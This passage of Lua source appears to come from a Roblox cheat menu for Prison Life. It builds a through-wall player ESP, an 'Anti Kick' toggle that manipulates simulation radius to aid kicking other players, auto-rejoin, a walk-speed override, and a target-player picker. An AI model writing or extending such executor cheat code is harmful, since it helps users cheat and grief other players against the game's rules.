	Text = "ESP SETTINGS",
	Font = Enum.Font.Ubuntu,
	TextSize = 14,
	TextColor3 = C.accent,
	TextXAlignment = Enum.TextXAlignment.Left,
	ZIndex = 11,
}, visualsView)

local visualsDivider = make("Frame", {
	Position = UDim2.fromOffset(12, 30),
	Size = UDim2.new(1, -24, 0, 1),
	BackgroundColor3 = C.outline,
	BackgroundTransparency = 0.6,
	BorderSizePixel = 0,
	ZIndex = 11,
}, visualsView)

local espScroll = make("ScrollingFrame", {
	Name = "EspScroll",
	Position = UDim2.fromOffset(12, 36),
	Size = UDim2.new(1, -24, 1, -42),
	BackgroundTransparency = 1,
	BorderSizePixel = 0,
	ScrollBarThickness = 3,
	ScrollBarImageColor3 = C.scrollThumb,
	CanvasSize = UDim2.new(0, 0, 0, 0),
	AutomaticCanvasSize = Enum.AutomaticSize.Y,
	ZIndex = 11,
}, visualsView)

local espLayout = make("UIListLayout", {
	SortOrder = Enum.SortOrder.LayoutOrder,
	Padding = UDim.new(0, 4),
}, espScroll)

local here_settings = {
    use_highlights = true,
    use_billboards = true,
    team_esp = true,
    enemy_esp = true,
    player_esp = false,
}

local GOLD_COLOR = Color3.fromRGB(255, 215, 0)
local HttpService = game:GetService("HttpService")
local MOK_PRESENCE_FILE = "mok_presence.json"
local mokUsers = {} -- [userId] = { ts = number, antiKick = boolean }

local function isMokUser(plr)
    local uid = plr and plr.UserId
    local info = uid and mokUsers[uid]
    if not info then return nil end
    if (os.time() - (info.ts or 0)) > 20 then
        mokUsers[uid] = nil
        return nil
    end
    return info
end

local function writeMokPresence()
    if type(isfile) ~= "function" or type(readfile) ~= "function" or type(writefile) ~= "function" then
        return
    end
    local data = {}
    local okExists, exists = pcall(isfile, MOK_PRESENCE_FILE)
    if okExists and exists then
        local okRead, raw = pcall(readfile, MOK_PRESENCE_FILE)
        if okRead and type(raw) == "string" and raw ~= "" then
            local okDec, parsed = pcall(HttpService.JSONDecode, HttpService, raw)
            if okDec and type(parsed) == "table" then
                data = parsed
            end
        end
    end
    local now = os.time()
    for k, v in pairs(data) do
        if type(v) ~= "table" or (now - (tonumber(v.ts) or 0)) > 20 then
            data[k] = nil
        end
    end
    if player then
        data[tostring(player.UserId)] = {
            ts = now,
            antiKick = loop == true,
        }
    end
    for k, v in pairs(data) do
        local uid = tonumber(k)
        if uid and type(v) == "table" then
            mokUsers[uid] = { ts = tonumber(v.ts) or now, antiKick = v.antiKick == true }
        end
    end
    local okEnc, encoded = pcall(HttpService.JSONEncode, HttpService, data)
    if okEnc and type(encoded) == "string" then
        pcall(writefile, MOK_PRESENCE_FILE, encoded)
    end
end

do
    local mokAlive = true
    local mokThread = task.spawn(function()
        while mokAlive do
            writeMokPresence()
            task.wait(4)
        end
    end)

    gui.Destroying:Connect(function()
        mokAlive = false
        if mokThread then pcall(task.cancel, mokThread) end
        table.clear(mokUsers)
    end)
end

local function team_check(team)
    local LocalPlayer = Players.LocalPlayer
    return (here_settings.team_esp and team == LocalPlayer.Team) or (here_settings.enemy_esp and team ~= LocalPlayer.Team)
end

-- ===== Carl Team ESP (Highlight outline + Tools / Name / [Distance] [HP/MaxHP] Billboard + Mok Gold/AntiKick) =====
local refreshEspAll
do
    local espRoot = nil
    local entries = {} -- [Player] = { hl, bb, tagLbl, toolsLbl, nameLbl, statLbl, char, toolsStr, nextToolScanAt, conns }
    local espConns = {}
    local renderConn = nil
    local MAX_HIGHLIGHTS = 28

    local TEAM_COLORS = {
        Guards    = Color3.fromRGB(70, 160, 255),
        Inmates   = Color3.fromRGB(255, 145, 45),
        Criminals = Color3.fromRGB(235, 65, 65),
    }

    local function getEspColor(plr)
        if isMokUser(plr) then
            return GOLD_COLOR
        end
        local t = plr and plr.Team
        local tName = t and t.Name or ""
        if TEAM_COLORS[tName] then
            return TEAM_COLORS[tName]
        end
        if plr and plr.TeamColor then
            local c = plr.TeamColor.Color
            return Color3.new(
                math.clamp(c.R * 1.15 + 0.08, 0, 1),
                math.clamp(c.G * 1.15 + 0.08, 0, 1),
                math.clamp(c.B * 1.15 + 0.08, 0, 1)
            )
        end
        return Color3.fromRGB(240, 230, 140)
    end

    local function getToolsSummary(plr)
        local seen = {}
        local list = {}
        local ch = plr.Character
        if ch then
            for _, inst in ipairs(ch:GetChildren()) do
                if inst:IsA("Tool") and not seen[inst.Name] then
                    seen[inst.Name] = true
                    table.insert(list, inst.Name)
                end
            end
        end
        local bp = plr:FindFirstChildOfClass("Backpack")
        if bp then
            for _, inst in ipairs(bp:GetChildren()) do
                if inst:IsA("Tool") and not seen[inst.Name] then
                    seen[inst.Name] = true
                    table.insert(list, inst.Name)
                end
            end
        end
        table.sort(list, function(a, b) return string.lower(a) < string.lower(b) end)
        return table.concat(list, "+")
    end

    local function getOrCreateRoot()
        if espRoot and espRoot.Parent then return espRoot end
        local parentGui = (gethui and gethui()) or nil
        if not parentGui then
            pcall(function() parentGui = game:GetService("CoreGui") end)
        end
        if not parentGui then
            local lp = Players.LocalPlayer
            parentGui = lp and lp:FindFirstChildOfClass("PlayerGui")
        end
        if not parentGui then return nil end
        local oldRoot = parentGui:FindFirstChild("leanwar container esp")
        if oldRoot then oldRoot:Destroy() end
        espRoot = Instance.new("Folder")
        espRoot.Name = "leanwar container esp"
        espRoot.Parent = parentGui
        return espRoot
    end

    local function destroyEntry(plr)
        local e = entries[plr]
        if not e then return end
        entries[plr] = nil
        for _, c in ipairs(e.conns) do
            pcall(function() c:Disconnect() end)
        end
        if e.hl then pcall(function() e.hl:Destroy() end) end
        if e.bb then pcall(function() e.bb:Destroy() end) end
    end

    local function ensureEntry(plr)
        if not here_settings.player_esp or not plr or plr == Players.LocalPlayer then return nil end
        local root = getOrCreateRoot()
        if not root then return nil end
        local e = entries[plr]
        if e and e.bb and e.bb.Parent then return e end
        destroyEntry(plr)

        local hl = Instance.new("Highlight")
        hl.Name = "ESPHighlight_" .. tostring(plr.UserId)
        hl.FillTransparency = 1
        hl.OutlineTransparency = 0
        hl.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
        hl.Enabled = false
        hl.Parent = root

        local bb = Instance.new("BillboardGui")
        bb.Name = "ESPBillboard_" .. tostring(plr.UserId)
        bb.AlwaysOnTop = true
        bb.ResetOnSpawn = false
        bb.MaxDistance = math.huge
        bb.Size = UDim2.fromOffset(240, 56)
        bb.StudsOffset = Vector3.new(0, 2.75, 0)
        bb.Enabled = false
        bb.Parent = root

        local stack = Instance.new("Frame")
        stack.Size = UDim2.new(1, 0, 1, 0)
        stack.BackgroundTransparency = 1
        stack.Parent = bb

        local layout = Instance.new("UIListLayout")
        layout.SortOrder = Enum.SortOrder.LayoutOrder
        layout.VerticalAlignment = Enum.VerticalAlignment.Bottom
        layout.HorizontalAlignment = Enum.HorizontalAlignment.Center
        layout.Padding = UDim.new(0, 0)
        layout.Parent = stack

        local function makeRow(order, textSize)
            local lbl = Instance.new("TextLabel")
            lbl.Size = UDim2.new(1, 0, 0, 13)
            lbl.BackgroundTransparency = 1
            lbl.Font = Enum.Font.Code
            lbl.TextSize = textSize
            lbl.TextStrokeColor3 = Color3.new(0, 0, 0)
            lbl.TextStrokeTransparency = 0
            lbl.TextXAlignment = Enum.TextXAlignment.Center
            lbl.TextTruncate = Enum.TextTruncate.AtEnd
            lbl.Text = ""
            lbl.LayoutOrder = order
            lbl.Parent = stack
            return lbl
        end

        e = {
            hl = hl,
            bb = bb,
            tagLbl = makeRow(0, 11),
            toolsLbl = makeRow(1, 11),
            nameLbl = makeRow(2, 12),
            statLbl = makeRow(3, 12),
            toolsStr = "",
            nextToolScanAt = 0,
            conns = {},
        }
        e.nameLbl.Text = plr.Name
        local function markToolsDirty()
            e.nextToolScanAt = 0
        end
        table.insert(e.conns, plr.ChildAdded:Connect(function(ch)
            if ch:IsA("Backpack") then
                markToolsDirty()
                table.insert(e.conns, ch.ChildAdded:Connect(markToolsDirty))
                table.insert(e.conns, ch.ChildRemoved:Connect(markToolsDirty))
            end
        end))
        local bp = plr:FindFirstChildOfClass("Backpack")
        if bp then
            table.insert(e.conns, bp.ChildAdded:Connect(markToolsDirty))
            table.insert(e.conns, bp.ChildRemoved:Connect(markToolsDirty))
        end
        table.insert(e.conns, plr.CharacterAdded:Connect(function(ch)
            e.char = ch
            markToolsDirty()
            table.insert(e.conns, ch.ChildAdded:Connect(function(inst)
                if inst:IsA("Tool") then markToolsDirty() end
            end))
            table.insert(e.conns, ch.ChildRemoved:Connect(function(inst)
                if inst:IsA("Tool") then markToolsDirty() end
            end))
        end))
        if plr.Character then
            e.char = plr.Character
            table.insert(e.conns, plr.Character.ChildAdded:Connect(function(inst)
                if inst:IsA("Tool") then markToolsDirty() end
            end))
            table.insert(e.conns, plr.Character.ChildRemoved:Connect(function(inst)
                if inst:IsA("Tool") then markToolsDirty() end
            end))
        end

        entries[plr] = e
        return e
    end

    local function stopEsp()
        if renderConn then
            pcall(function() renderConn:Disconnect() end)
            renderConn = nil
        end
        for _, c in ipairs(espConns) do
            pcall(function() c:Disconnect() end)
        end
        table.clear(espConns)
        for plr in pairs(entries) do
            destroyEntry(plr)
        end
        if espRoot then
            pcall(function() espRoot:Destroy() end)
            espRoot = nil
        end
    end

    local function startEsp()
        if renderConn then return end
        getOrCreateRoot()

        for _, plr in ipairs(Players:GetPlayers()) do
            ensureEntry(plr)
        end
        table.insert(espConns, Players.PlayerAdded:Connect(function(plr)
            ensureEntry(plr)
        end))
        table.insert(espConns, Players.PlayerRemoving:Connect(function(plr)
            destroyEntry(plr)
        end))

        local highlightSortBuf = {}
        renderConn = RunService.RenderStepped:Connect(function()
            if not here_settings.player_esp then
                stopEsp()
                return
            end
            local now = os.clock()
            local cam = workspace.CurrentCamera
            local lp = Players.LocalPlayer
            local lpChar = lp and lp.Character
            local lpRoot = lpChar and lpChar:FindFirstChild("HumanoidRootPart")
            local originPos = (lpRoot and lpRoot:IsA("BasePart") and lpRoot.Position)
                or (cam and cam.CFrame.Position)
                or Vector3.zero

            table.clear(highlightSortBuf)
            for _, plr in ipairs(Players:GetPlayers()) do
                if plr ~= lp then
                    local e = ensureEntry(plr)
                    local ch = plr.Character
                    local hum = ch and ch:FindFirstChildOfClass("Humanoid")
                    local head = ch and ch:FindFirstChild("Head")
                    local rootPart = (ch and ch:FindFirstChild("HumanoidRootPart")) or head
                    local showTeam = team_check(plr.Team)
                    if e and showTeam and ch and hum and hum.Health > 0 and rootPart and rootPart:IsA("BasePart") then
                        local mokInfo = isMokUser(plr)
                        local col = getEspColor(plr)
                        local dist = math.floor((rootPart.Position - originPos).Magnitude + 0.5)
                        if now >= e.nextToolScanAt then
                            e.nextToolScanAt = now + 0.35
                            e.toolsStr = getToolsSummary(plr)
                        end
                        if mokInfo then
                            e.tagLbl.Text = mokInfo.antiKick and "[MOK | ANTIKICK ON]" or "[MOK USER]"
                            e.tagLbl.TextColor3 = GOLD_COLOR
                            e.tagLbl.Visible = true
                            e.hl.FillColor = GOLD_COLOR
                            e.hl.FillTransparency = 0.8
                        else
                            e.tagLbl.Text = ""
                            e.tagLbl.Visible = false
                            e.hl.FillTransparency = 1
                        end
                        e.toolsLbl.Text = e.toolsStr
                        e.toolsLbl.Visible = e.toolsStr ~= ""
                        e.toolsLbl.TextColor3 = col
                        e.nameLbl.Text = plr.Name
                        e.nameLbl.TextColor3 = col
                        e.statLbl.Text = string.format("[%dm] [%d/%d]",
                            dist,
                            math.max(0, math.floor(hum.Health + 0.5)),
                            math.max(1, math.floor(hum.MaxHealth + 0.5))
                        )
                        e.statLbl.TextColor3 = col

                        e.bb.Adornee = head or rootPart
                        e.bb.Enabled = here_settings.use_billboards
                        e.hl.Adornee = ch
                        e.hl.OutlineColor = col
                        if here_settings.use_highlights then
                            table.insert(highlightSortBuf, { entry = e, dist = dist })
                        else
                            e.hl.Enabled = false
                        end
                    elseif e then
                        e.bb.Enabled = false
                        e.hl.Enabled = false
                    end
                end
            end

            table.sort(highlightSortBuf, function(a, b) return a.dist < b.dist end)
            for idx, item in ipairs(highlightSortBuf) do
                item.entry.hl.Enabled = idx <= MAX_HIGHLIGHTS
            end
        end)
    end

    refreshEspAll = function()
        if here_settings.player_esp then
            startEsp()
        else
            stopEsp()
        end
    end

    gui.Destroying:Connect(stopEsp)
end

local playerEspToggle = makeRowToggle(espScroll, "player esp", 1, function(val)
    here_settings.player_esp = val
    refreshEspAll()
end, here_settings.player_esp)

local infoToggle = makeRowToggle(espScroll, "show info", 2, function(val)
    here_settings.use_billboards = val
end, here_settings.use_billboards)

local highlightToggle = makeRowToggle(espScroll, "highlight", 3, function(val)
    here_settings.use_highlights = val
end, here_settings.use_highlights)

local teamToggle = makeRowToggle(espScroll, "team esp", 4, function(val)
    here_settings.team_esp = val
end, here_settings.team_esp)

local enemyToggle = makeRowToggle(espScroll, "enemy esp", 5, function(val)
    here_settings.enemy_esp = val
end, here_settings.enemy_esp)

local miscView = make("Frame", {
    Name = "MiscView",
    Position = UDim2.fromOffset(0, 0),
    Size = UDim2.new(1, 0, 1, 0),
    BackgroundColor3 = C.window,
    BackgroundTransparency = 0.1,
    BorderSizePixel = 0,
    ClipsDescendants = true,
    Visible = false,
    ZIndex = 10,
}, content)
squareCorners(miscView)

local miscTitle = make("TextLabel", {
    Name = "MiscTitle",
    Position = UDim2.fromOffset(12, 8),
    Size = UDim2.new(1, -24, 0, 20),
    BackgroundTransparency = 1,
    Text = "MISC SETTINGS",
    Font = Enum.Font.Ubuntu,
    TextSize = 14,
    TextColor3 = C.accent,
    TextXAlignment = Enum.TextXAlignment.Left,
    ZIndex = 11,
}, miscView)

local miscDivider = make("Frame", {
    Position = UDim2.fromOffset(12, 30),
    Size = UDim2.new(1, -24, 0, 1),
    BackgroundColor3 = C.outline,
    BackgroundTransparency = 0.6,
    BorderSizePixel = 0,
    ZIndex = 11,
}, miscView)

local miscScroll = make("ScrollingFrame", {
    Name = "MiscScroll",
    Position = UDim2.fromOffset(12, 36),
    Size = UDim2.new(1, -24, 1, -42),
    BackgroundTransparency = 1,
    BorderSizePixel = 0,
    ScrollBarThickness = 3,
    ScrollBarImageColor3 = C.scrollThumb,
    CanvasSize = UDim2.new(0, 0, 0, 0),
    AutomaticCanvasSize = Enum.AutomaticSize.Y,
    ZIndex = 11,
}, miscView)

local miscLayout = make("UIListLayout", {
    SortOrder = Enum.SortOrder.LayoutOrder,
    Padding = UDim.new(0, 4),
}, miscScroll)

do
    local enabled = false
    local connection
    local removalConnection
    local records = {}
    local lastScan = -math.huge
    local overlap = OverlapParams.new()
    overlap.FilterType = Enum.RaycastFilterType.Exclude
    pcall(function() overlap.CollisionGroup = "Players" end)
    local carOverlap = OverlapParams.new()
    carOverlap.FilterType = Enum.RaycastFilterType.Include
    carOverlap.MaxParts = 1
    local allowedStates = {
        [Enum.HumanoidStateType.Running] = true,
        [Enum.HumanoidStateType.Jumping] = true,
        [Enum.HumanoidStateType.Freefall] = true,
        [Enum.HumanoidStateType.Landed] = true,
        [Enum.HumanoidStateType.FallingDown] = true,
        [Enum.HumanoidStateType.GettingUp] = true,
        [Enum.HumanoidStateType.Climbing] = true,
        [Enum.HumanoidStateType.Seated] = true,
        [Enum.HumanoidStateType.Ragdoll] = true,
        [Enum.HumanoidStateType.Dead] = true,
        [Enum.HumanoidStateType.None] = true,
    }

    local function flag(other, record, reason)
        if record.flagged then return end
        record.flagged = true
        local message = other.Name .. " may be cheating (" .. reason .. ")"
        warn("[CheatDetector] " .. message)
        pcall(function()
            StarterGui:SetCore("SendNotification", {Title = "CheatDetector", Text = message, Duration = 10})
        end)
    end

    local function updateEvidence(other, record, reason, detected)
        record.counts[reason] = detected and (record.counts[reason] or 0) + 1 or 0
        if record.counts[reason] >= 20 then flag(other, record, reason) end
    end

    local function insideSolid(position)
        for _, part in ipairs(workspace:GetPartBoundsInBox(CFrame.new(position), Vector3.new(0.1, 0.1, 0.1), overlap)) do
            if part:IsA("Part") and part.Shape == Enum.PartType.Block and part.CanCollide then
                local point = part.CFrame:PointToObjectSpace(position)
                local halfSize = part.Size * 0.5
                if math.abs(point.X) < halfSize.X and math.abs(point.Y) < halfSize.Y and math.abs(point.Z) < halfSize.Z then
                    return true
                end
            end
        end
        return false
    end

    local function step()
        local now = os.clock()
        if now - lastScan < 0.05 then return end
        lastScan = now
        local players = Players:GetPlayers()
        local cars = workspace:FindFirstChild("CarContainer")
        local excluded = {}
        if cars then table.insert(excluded, cars) end
        local doors = workspace:FindFirstChild("Doors")
        if doors then table.insert(excluded, doors) end
        for _, other in ipairs(players) do
            if other.Character then table.insert(excluded, other.Character) end
        end
        overlap.FilterDescendantsInstances = excluded
        carOverlap.FilterDescendantsInstances = cars and {cars} or {}

        for _, other in ipairs(players) do
            if other ~= player then
                local character = other.Character
                local humanoid = character and character:FindFirstChildOfClass("Humanoid")
                local root = character and character:FindFirstChild("HumanoidRootPart")
                local head = character and character:FindFirstChild("Head")
                if character and humanoid and humanoid.Health > 0 and root and head then
                    local record = records[other]
                    if not record or record.character ~= character then
                        record = {character = character, spawned = now, position = root.Position, sampledAt = now, counts = {}}
                        records[other] = record
                    elseif not record.flagged and now - record.spawned >= 1 then
                        local position = root.Position
                        local state = humanoid:GetState()
                        local seated = humanoid.SeatPart ~= nil
                        local nearCar = cars and #workspace:GetPartBoundsInRadius(position, 30, carOverlap) > 0
                        local velocity = root.AssemblyLinearVelocity
                        updateEvidence(other, record, "phase/noclip", insideSolid(head.Position))
                        if not allowedStates[state] then flag(other, record, "invalid state " .. state.Name) end
                        updateEvidence(other, record, "speed", not seated and not nearCar and Vector3.new(velocity.X, 0, velocity.Z).Magnitude > 26)
                        updateEvidence(other, record, "highjump", not seated and velocity.Y > 50)
                        local elapsed = now - record.sampledAt
                        if not seated and not nearCar and elapsed <= 0.5 then
                            local delta = position - record.position
                            if Vector3.new(delta.X, 0, delta.Z).Magnitude >= 20 then flag(other, record, "teleport") end
                        end
                        if seated or elapsed >= 0.2 then
                            record.position = position
                            record.sampledAt = now
                        end
                    end
                else
                    records[other] = nil
                end
            end
        end
    end

    local function setEnabled(value)
        enabled = value == true
        if enabled then
            if connection then return end
            lastScan = -math.huge
            connection = RunService.Heartbeat:Connect(step)
            removalConnection = Players.PlayerRemoving:Connect(function(other) records[other] = nil end)
        else
            if connection then connection:Disconnect() connection = nil end
            if removalConnection then removalConnection:Disconnect() removalConnection = nil end
            table.clear(records)
        end
    end

    makeRowToggle(miscScroll, "Cheat Detector", 4, setEnabled, false)
    gui.Destroying:Connect(function() setEnabled(false) end)
end

local bypassToggle = makeRowToggle(miscScroll, "Anti Kick", 1, function(val)
    loop = val
    writeMokPresence()
    
    if val then
        task.spawn(function()
            while task.wait() and loop do
                setsimulationradius(0)
            end
        end)
    else
        setsimulationradius(1000)
        player.ReplicationFocus=workspace
    end
end, false)

local bypassWarning = make("TextLabel", {
    Size = UDim2.new(1, 0, 0, 28),
    BackgroundTransparency = 1,
    Text = "Disabled on default - make sure to disable this once you want to kick other people again, else it won't work.",
    Font = Enum.Font.Ubuntu,
    TextSize = 10,
    TextColor3 = C.muted,
    TextXAlignment = Enum.TextXAlignment.Left,
    TextWrapped = true,
    LayoutOrder = 2,
    ZIndex = 12,
}, miscScroll)

local AUTOREJOIN_FILE = "mok_autorejoin.txt"
local function loadAutoRejoinState()
    if type(isfile) == "function" and type(readfile) == "function" then
        local ok, exists = pcall(isfile, AUTOREJOIN_FILE)
        if ok and exists then
            local okRead, content = pcall(readfile, AUTOREJOIN_FILE)
            if okRead and type(content) == "string" then
                return content:match("^%s*(.-)%s*$") == "1"
            end
        end
    end
    return false
end

local function saveAutoRejoinState(enabled)
    if type(writefile) == "function" then
        pcall(writefile, AUTOREJOIN_FILE, enabled and "1" or "0")
    end
end

local autoRejoinEnabled = loadAutoRejoinState()
local TeleportService = game:GetService("TeleportService")
local GuiService = game:GetService("GuiService")
local CoreGui = game:GetService("CoreGui")

local arSavedPlaceId = game.PlaceId
local arSavedJobId = game.JobId
local arTriggered = false
local arAttempts = 0
local arInitFailedCount = 0
local arThread = nil
local arPollThread = nil
local arPromptThread = nil
local arConns = {}

local function arClearConns()
    for _, c in ipairs(arConns) do pcall(function() c:Disconnect() end) end
    table.clear(arConns)
end

local function arCaptureServerIds()
    local pid = game.PlaceId
    if pid and pid ~= 0 then arSavedPlaceId = pid end
    local jid = game.JobId
    if type(jid) == "string" and jid ~= "" then arSavedJobId = jid end
end

local function arIsNormalLeaveMsg(msg)
    if type(msg) ~= "string" then return false end
    local l = string.lower(msg)
    return l:find("disconnectclientinitiated", 1, true) ~= nil
        or l:find("clientinitiated", 1, true) ~= nil
end

local function arTriggerRejoin()
    if not autoRejoinEnabled or arTriggered then return end
    arCaptureServerIds()
    arTriggered = true
    arAttempts = 0
    arInitFailedCount = 0
    if arThread then pcall(task.cancel, arThread); arThread = nil end
    arThread = task.spawn(function()
        while autoRejoinEnabled and arTriggered do
            arAttempts += 1
            local lp = Players.LocalPlayer
            local ok = false
            if lp and arSavedPlaceId and arSavedPlaceId ~= 0 then
                if type(arSavedJobId) == "string" and arSavedJobId ~= "" and arAttempts <= 2 and arInitFailedCount < 2 then
                    ok = pcall(TeleportService.TeleportToPlaceInstance, TeleportService, arSavedPlaceId, arSavedJobId, lp)
                else
                    ok = pcall(TeleportService.Teleport, TeleportService, arSavedPlaceId, lp)
                end
            end
            task.wait(2.5)
        end
    end)
end

local function arInspectErrorState()
    if not autoRejoinEnabled or arTriggered then return end
    local okMsg, msg = pcall(function() return GuiService:GetErrorMessage() end)
    if okMsg and type(msg) == "string" and msg ~= "" then
        if arIsNormalLeaveMsg(msg) then return end
        arTriggerRejoin()
        return
    end
    local okCode, code = pcall(function() return GuiService:GetErrorCode() end)
    if okCode and code and code ~= Enum.ConnectionError.OK then
        local codeStr = tostring(code)
        if string.lower(codeStr):find("disconnectlua", 1, true) then return end
        arTriggerRejoin()
        return
    end
    local okPrompt, hasPrompt = pcall(function()
        local rpg = CoreGui:FindFirstChild("RobloxPromptGui")
        local overlay = rpg and rpg:FindFirstChild("promptOverlay")
        local ep = overlay and overlay:FindFirstChild("ErrorPrompt")
        return ep ~= nil and (not ep:IsA("GuiObject") or ep.Visible)
    end)
    if okPrompt and hasPrompt then
        arTriggerRejoin()
    end
end

local function stopAutoRejoin()
    arTriggered = false
    arAttempts = 0
    arInitFailedCount = 0
    if arThread then pcall(task.cancel, arThread); arThread = nil end
    if arPollThread then pcall(task.cancel, arPollThread); arPollThread = nil end
    if arPromptThread then pcall(task.cancel, arPromptThread); arPromptThread = nil end
    arClearConns()
end

local function startAutoRejoin()
    stopAutoRejoin()
    if not autoRejoinEnabled then return end
    arCaptureServerIds()
    table.insert(arConns, GuiService.ErrorMessageChanged:Connect(function()
        local okMsg, msg = pcall(function() return GuiService:GetErrorMessage() end)
        if okMsg and type(msg) == "string" and msg ~= "" and not arIsNormalLeaveMsg(msg) then
            arTriggerRejoin()
        end
    end))
    table.insert(arConns, TeleportService.TeleportInitFailed:Connect(function()
        if autoRejoinEnabled then
            arInitFailedCount += 1
        end
    end))
    arPromptThread = task.spawn(function()
        local okOv, overlay = pcall(function()
            local rpg = CoreGui:WaitForChild("RobloxPromptGui", 10)
            return rpg and rpg:WaitForChild("promptOverlay", 10)
        end)
        if okOv and overlay and autoRejoinEnabled then
            table.insert(arConns, overlay.ChildAdded:Connect(function(child)
                if child and child.Name == "ErrorPrompt" then
                    arTriggerRejoin()
                end
            end))
            arInspectErrorState()
        end
    end)
    arPollThread = task.spawn(function()
        while autoRejoinEnabled do
            if not arTriggered then
                arCaptureServerIds()
            end
            arInspectErrorState()
            task.wait(0.4)
        end
    end)
end

local autoRejoinToggle = makeRowToggle(miscScroll, "Auto Rejoin", 3, function(val)
    autoRejoinEnabled = val
    saveAutoRejoinState(val)
    if val then
        startAutoRejoin()
    else
        stopAutoRejoin()
    end
end, autoRejoinEnabled)

if autoRejoinEnabled then
    startAutoRejoin()
end
local LWS = 16
local shiftHeld = false

UserInputService.InputBegan:Connect(function(input, processed)
    if processed then return end
    if input.KeyCode == Enum.KeyCode.LeftShift or input.KeyCode == Enum.KeyCode.RightShift then
        shiftHeld = true
    end
end)

UserInputService.InputEnded:Connect(function(input)
    if input.KeyCode == Enum.KeyCode.LeftShift or input.KeyCode == Enum.KeyCode.RightShift then
        shiftHeld = false
    end
end)
task.spawn(function()
    local Character = player.Character or player.CharacterAdded:Wait()
    player.CharacterAdded:Connect(function(Char)
        local Humanoid = Char:WaitForChild("Humanoid")
        while task.wait() and Char.Parent do
            if shiftHeld then
                Humanoid.WalkSpeed = LWS * 1.5
            else
                Humanoid.WalkSpeed = LWS
            end
        end
    end)
    local Humanoid = Character:WaitForChild("Humanoid")
    while task.wait() and Character.Parent do
        if shiftHeld then
            Humanoid.WalkSpeed = LWS * 1.5
        else
            Humanoid.WalkSpeed = LWS
        end
    end
end)
gui.Destroying:Connect(stopAutoRejoin)

keybinds.view = make("Frame", {
    Name = "KeybindsView",
    Position = UDim2.fromOffset(0, 0),
    Size = UDim2.new(1, 0, 1, 0),
    BackgroundColor3 = C.window,
    BackgroundTransparency = 0.1,
    BorderSizePixel = 0,
    ClipsDescendants = true,
    Visible = false,
    ZIndex = 10,
}, content)
squareCorners(keybinds.view)

local plView = make("Frame", {
	Name = "PLView",
	Position = UDim2.fromOffset(0, 0),
	Size = UDim2.new(1, 0, 1, 0),
	BackgroundColor3 = C.window,
	BackgroundTransparency = 0.1,
	BorderSizePixel = 0,
	ClipsDescendants = true,
	Visible = false,
	ZIndex = 10,
}, content)
squareCorners(plView)

local plTitle = make("TextLabel", {
	Name = "PLTitle",
	Position = UDim2.fromOffset(12, 8),
	Size = UDim2.new(1, -24, 0, 20),
	BackgroundTransparency = 1,
	Text = "PRISON LIFE",
	Font = Enum.Font.Ubuntu,
	TextSize = 14,
	TextColor3 = C.accent,
	TextXAlignment = Enum.TextXAlignment.Left,
	ZIndex = 11,
}, plView)

local plDivider = make("Frame", {
	Position = UDim2.fromOffset(12, 30),
	Size = UDim2.new(1, -24, 0, 1),
	BackgroundColor3 = C.outline,
	BackgroundTransparency = 0.6,
	BorderSizePixel = 0,
	ZIndex = 11,
}, plView)

local targetInputContainer = make("Frame", {
	Position = UDim2.fromOffset(12, 36),
	Size = UDim2.new(1, -24, 0, 28),
	BackgroundColor3 = C.tab,
	BackgroundTransparency = 0.4,
	BorderSizePixel = 0,
	ZIndex = 11,
}, plView)
squareCorners(targetInputContainer)
outline(targetInputContainer)

local targetInput = make("TextBox", {
	Position = UDim2.fromOffset(6, 0),
	Size = UDim2.new(1, -12, 1, 0),
	BackgroundTransparency = 1,
	BorderSizePixel = 0,
	Text = "",
	PlaceholderText = "target player name (3+ chars to autofill)...",
	PlaceholderColor3 = C.muted,
	Font = Enum.Font.Ubuntu,
	TextSize = 11,
	TextColor3 = C.text,
	TextXAlignment = Enum.TextXAlignment.Left,
	ZIndex = 12,
}, targetInputContainer)

local autofillDropdown = make("Frame", {
	Position = UDim2.fromOffset(12, 66),
	Size = UDim2.new(1, -24, 0, 0),
	BackgroundColor3 = C.editor,
	BackgroundTransparency = 0.1,
	BorderSizePixel = 0,
	Visible = false,
	ZIndex = 30,
}, plView)
squareCorners(autofillDropdown)
outline(autofillDropdown)

local autofillLayout = make("UIListLayout", {
	SortOrder = Enum.SortOrder.LayoutOrder,
	Padding = UDim.new(0, 2),
}, autofillDropdown)

local autofillPadding = make("UIPadding", {
	PaddingTop = UDim.new(0, 4),
	PaddingBottom = UDim.new(0, 4),
	PaddingLeft = UDim.new(0, 4),
	PaddingRight = UDim.new(0, 4),
}, autofillDropdown)

local function hideAutofill()
	autofillDropdown.Visible = false
	for _, child in ipairs(autofillDropdown:GetChildren()) do
		if child:IsA("TextButton") then child:Destroy() end
	end
end

local function showAutofill(query)
	hideAutofill()
	if #query < 3 then return end
	local matches = {}
	local lowerQuery = query:lower()
	for _, p in ipairs(Players:GetPlayers()) do
		if p == player then continue end
		if p.Name:lower():sub(1, #lowerQuery) == lowerQuery or p.DisplayName:lower():sub(1, #lowerQuery) == lowerQuery then
			table.insert(matches, p)
		end
	end
	if #matches == 0 then return end
	local height = math.min(#matches, 5) * 22 + 8
	autofillDropdown.Size = UDim2.new(1, -24, 0, height)
	autofillDropdown.Visible = true
	for i, p in ipairs(matches) do
		if i > 5 then break end
		local item = make("TextButton", {
			Size = UDim2.new(1, 0, 0, 20),
			BackgroundColor3 = C.tab,
			BackgroundTransparency = 0.6,
			BorderSizePixel = 0,
			Text = p.DisplayName .. " (@" .. p.Name .. ")",
			Font = Enum.Font.Ubuntu,
			TextSize = 10,
			TextColor3 = C.text,
			TextXAlignment = Enum.TextXAlignment.Left,
			AutoButtonColor = false,
			LayoutOrder = i,
			ZIndex = 31,
		}, autofillDropdown)
		squareCorners(item)
		make("UIPadding", { PaddingLeft = UDim.new(0, 6) }, item)
		
		item.MouseEnter:Connect(function()
			TweenService:Create(item, TweenInfo.new(0.1), { BackgroundTransparency = 0.3 }):Play()
		end)
		item.MouseLeave:Connect(function()
			TweenService:Create(item, TweenInfo.new(0.1), { BackgroundTransparency = 0.6 }):Play()
		end)
		item.Activated:Connect(function()
			targetInput.Text = p.Name
			hideAutofill()
		end)
	end
end

targetInput:GetPropertyChangedSignal("Text"):Connect(function()
	if targetInput.Text == "" then
		hideAutofill()
		return
	end
	showAutofill(targetInput.Text)
end)

local plScroll = make("ScrollingFrame", {
	Name = "PLScroll",
	Position = UDim2.fromOffset(12, 70),
	Size = UDim2.new(1, -24, 1, -76),
	BackgroundTransparency = 1,
	BorderSizePixel = 0,
	ScrollBarThickness = 3,
	ScrollBarImageColor3 = C.scrollThumb,
